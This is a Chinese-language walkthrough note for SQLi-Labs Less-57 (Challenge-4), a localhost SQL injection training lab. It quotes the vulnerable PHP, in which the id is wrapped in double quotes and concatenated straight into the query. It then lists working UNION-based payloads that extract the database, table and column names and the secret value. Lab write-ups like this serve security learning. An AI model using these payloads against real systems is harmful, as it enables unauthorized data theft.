# SQLi-Labs Less-57 Challenge-4 通关笔记

> 这一关看着像数字型，**其实是双引号包裹的**。
>
> 源码里有一句 `$id = '"'.$id.'"';`——很容易漏看。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-57 (Challenge-4) |
| 地址 | `http://localhost/sqli-labs/Less-57/` |
| 闭合 | **`"`** |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$id=$_GET['id'];
$id = '"'.$id.'"';                                  // ★ 关键
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
```

**等价于 `id="$id"` → 闭合 `"`**

---

## 三、payload

```
# 确认闭合
?id=-1" union select 1,2,3 -- 
# → Login name:2

# 库名
?id=-1" union select 1,database(),3 -- 

# 表名
?id=-1" union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1" union select 1,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1" union select 1,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- **别被 `id=$id` 骗了**——前面有一句加双引号
- 用 `'` 打不通，必须 `"`

**我实测：用 `'` 时页面不返回任何东西；换成 `"` 立刻出数据。**

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `"`（源码里加的） |
| 教训 | 一定要看完整的 `$id` 处理链 |
